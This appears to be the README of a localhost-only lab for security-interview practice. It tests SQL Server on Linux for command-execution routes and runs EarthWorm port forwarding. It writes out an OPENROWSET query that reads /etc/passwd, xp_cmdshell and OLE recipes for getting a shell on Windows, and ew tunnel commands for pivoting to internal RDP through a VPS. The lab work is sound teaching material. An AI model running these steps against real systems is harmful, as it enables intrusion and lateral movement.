# MSSQL 取 shell（平台边界验证）+ ew 端口转发实验台 · mssql-shell-lab

配套绿盟面经第 21、36、40 题；与 `oracle-shell-lab` 形成对照。所有组件只监听 `127.0.0.1`，纯本地。

> **实测后修正的结论（2026-12-25）**：SQL Server 2022 on Linux 里 **`xp_cmdshell` 和 OLE Automation 都不可用**
> （`sp_configure` 报 15392「该选项不受此版本支持」），微软文档也把系统扩展存储过程列为 Linux 不支持的功能。
> 经典"SQL Server 拿 shell"三件套（xp_cmdshell / OLE / CLR）都是 **Windows 版 SQL Server** 的。
> 所以本靶场的 MSSQL 半边是**平台边界反证 + OPENROWSET 读文件**，不是"Linux 上拿到 OS shell"。

## 一、目录

- `docker-compose.yml`：SQL Server 2022 Developer（`mcr.microsoft.com/mssql/server:2022-latest`，amd64 镜像，127.0.0.1:11433→1433）
- `sql/00_probe.sql`：身份 / 权限 / 数据库 / `show advanced options`、`xp_cmdshell` 当前状态
- `sql/01_enable_xp_cmdshell.sql`：试图打开 `xp_cmdshell`（Linux 上预期 15392）
- `sql/02_xp_cmdshell.sql`：试图 `xp_cmdshell 'id'` 等（Linux 上 15281）
- `sql/03_ole_test.sql`：试图打开 OLE Automation（Linux 上 15392）
- `sql/04_file_read_test.sql`：`OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB)` 读文件（Linux 可用）
- `mssql.py`：宿主机驱动（`docker exec sqlcmd`），子命令 `check / probe / enable / xp / ole / file / sql / all`
- `tools/ew` + `tools/ew_Readme.txt`：EarthWorm 官方 Mac 版（x86_64，Rosetta 运行）
- `rdp_dummy.py`：`127.0.0.1:13389` 的假"3389"（回 `RDP-DUMMY-3389-BANNER`）
- `ew_lab.py`：ew 三组转发实验；`verify.py`：总自检（ew 5 项 + MSSQL 5 项，实测 **10/10**）
- `evidence/mssql_report.json`、`evidence/ew_report.json`：实测证据
- `练习手册.md`：分关步骤、原理、报错判读、认知纠错

## 二、快速开始

```bash
cd /Users/liyuhang/代码库/靶场/mssql-shell-lab

docker compose up -d && docker compose ps        # 约 8 秒 healthy（amd64 模拟）
/Users/liyuhang/.local/bin/python3.12 mssql.py check
/Users/liyuhang/.local/bin/python3.12 mssql.py all      # probe → enable → xp → ole → file，落盘证据
/Users/liyuhang/.local/bin/python3.12 ew_lab.py         # ew 三组转发，落盘证据
/Users/liyuhang/.local/bin/python3.12 verify.py         # 10/10
```

停容器：`docker compose down`。

## 三、MSSQL 实测（5 项断言）

- **probe**：`Microsoft SQL Server 2022 (RTM-CU28-GDR) ... 16.0.4335.5 (X64)` / `Developer Edition (64-bit) on Linux (Ubuntu 22.04.5 LTS) <X64>`；
  `sa|is_sysadmin=1`；初始 `show advanced options|0|1|0|0`；此时 `sp_configure 'xp_cmdshell'` 报 **Msg 15123**「option does not exist, or it may be an advanced option」
- **enable（xp_cmdshell）**：`show advanced options` 0→1；随后 `sp_configure 'xp_cmdshell',1` 报
  **Msg 15392**：`The specified option 'xp_cmdshell' is not supported by this edition of SQL Server and cannot be changed using sp_configure.`
  回读 `xp_cmdshell|0|1|0|0`（改不动）
- **xp**：`EXEC xp_cmdshell 'id'` 五次全报 **Msg 15281**：`SQL Server blocked access to procedure 'sys.xp_cmdshell' ... component is turned off`
- **ole**：`sp_configure 'Ole Automation Procedures', 1` 同样 **Msg 15392**（选项不支持）
- **file**：`SELECT * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) AS x` 读出 `root:x:0:0:root:/root:/bin/bash` → **任意读可用**
- 微软文档（Linux 上不支持的功能）列了：系统扩展存储过程（xp_cmdshell 等）、OLE Automation、
  `EXTERNAL_ACCESS/UNSAFE` 的 CLR 程序集、SQL Server Agent 的 CmdExec/PowerShell 子系统

**Windows 版的经典三条路（文档/参考知识，本机未实测——没有 Windows）**：
- `xp_cmdshell`：sysadmin → `sp_configure 'show advanced options',1` + `RECONFIGURE` → `sp_configure 'xp_cmdshell',1` + `RECONFIGURE` → `EXEC xp_cmdshell '<cmd>'`（默认关闭；执行身份是服务账号）
- OLE Automation：`sp_OACreate 'WScript.Shell'` + `sp_OAMethod 'Run'`（同样 sysadmin + `Ole Automation Procedures=1`）
- CLR 程序集：`clr enabled=1` + `CREATE ASSEMBLY`（UNSAFE/EXTERNAL_ACCESS）+ 注册存储过程

## 四、ew 端口转发：3/3 实测通过

本机没有真 RDP：用 `127.0.0.1:13389`（`rdp_dummy`）模拟"内网目标 3389"；VPS 用 127.0.0.1 其他端口模拟。

- **lcx_tran 正向** — `ew -s lcx_tran -l 13390 -f 127.0.0.1 -g 13389` → banner `RDP-DUMMY-3389-BANNER` ✓
- **lcx_listen + lcx_slave 反向** — `ew -s lcx_listen -l 13391 -e 18888` 与
  `ew -s lcx_slave -d 127.0.0.1 -e 18888 -f 127.0.0.1 -g 13389` → banner ✓
- **ssocksd 正向 SOCKS5** — `ew -s ssocksd -l 11080`，Python 发 SOCKS5 CONNECT 到 13389 → banner ✓

`ew` 版本 `VERSION : free1.2`（Mach-O x86_64，Rosetta）。

真实命令把 `13389/127.0.0.1` 换成 `内网IP:3389`：

- 能主动连目标：`ew -s lcx_tran -l 13390 -f <内网IP> -g 3389`
- 只能反连 VPS：VPS `ew -s lcx_listen -l 13391 -e 18888`；内网机 `ew -s lcx_slave -d <VPS> -e 18888 -f 127.0.0.1 -g 3389`

## 五、和 `oracle-shell-lab` 的对照

- **Oracle**（Linux，三条通）：`DBMS_SCHEDULER` 外部作业 / Java 存储过程 `Runtime.exec` / `UTL_FILE` 读写 → DBA 可跨到 OS
- **SQL Server on Linux**（本机实测）：向 OS 跨越的通道全被平台拿掉（xp_cmdshell/OLE/Agent/UNSAFE CLR 不支持或不可用）；
  剩下 `OPENROWSET(BULK)` 只能读文件
- **SQL Server on Windows**（文档）：xp_cmdshell / OLE / CLR / Agent 都存在且默认多关闭，需高权（sysadmin）
- 共同点：**前提都是最高数据库权限；利用的是合法高权功能被滥用**

## 六、面试口径（第 21 / 36 / 40 题）

- **SQL Server 拿 shell 用什么组件** —— 先分平台：
  - Windows：`xp_cmdshell`（最典型；默认关闭；sysadmin；show advanced options + xp_cmdshell + RECONFIGURE）；OLE Automation（`sp_OACreate 'WScript.Shell'`）；CLR 程序集；Agent 作业。
  - Linux：**这些都不支持**——我实测 Linux 容器里 `sp_configure 'xp_cmdshell',1` 和 `'Ole Automation Procedures',1` 都是 Msg 15392；调 `xp_cmdshell` 是 15281；只能 `OPENROWSET(BULK)` 读文件。
- **ew 把本地 3389 转发要什么命令**：正向 `ew -s lcx_tran -l 13390 -f <内网IP> -g 3389`；反向 VPS `ew -s lcx_listen -l 13391 -e 18888` + 内网 `ew -s lcx_slave -d <VPS> -e 18888 -f 127.0.0.1 -g 3389`。我用 13389 的模拟服务把 `lcx_tran / lcx_listen+lcx_slave / ssocksd` 三种都跑通了。
- **用 ew 怎么打内网**：能直连就 `lcx_tran`/`ssocksd`；只能出 VPS 就 `lcx_listen+lcx_slave`；多端口 `ssocksd` + proxychains。

## 七、边界

- 只绑 `127.0.0.1`；没有对任何外部主机/真实内网转发；`rdp_dummy` 只回一行 banner，不是真 RDP
- `tools/ew` 来自 `github.com/idlefire/ew`（保留原 Readme），仅本地教学
- Windows 的 xp_cmdshell / OLE 配方是文档知识，**本机没有 Windows，没实测**；Linux 的 15392 / 15281 / OPENROWSET 是实测
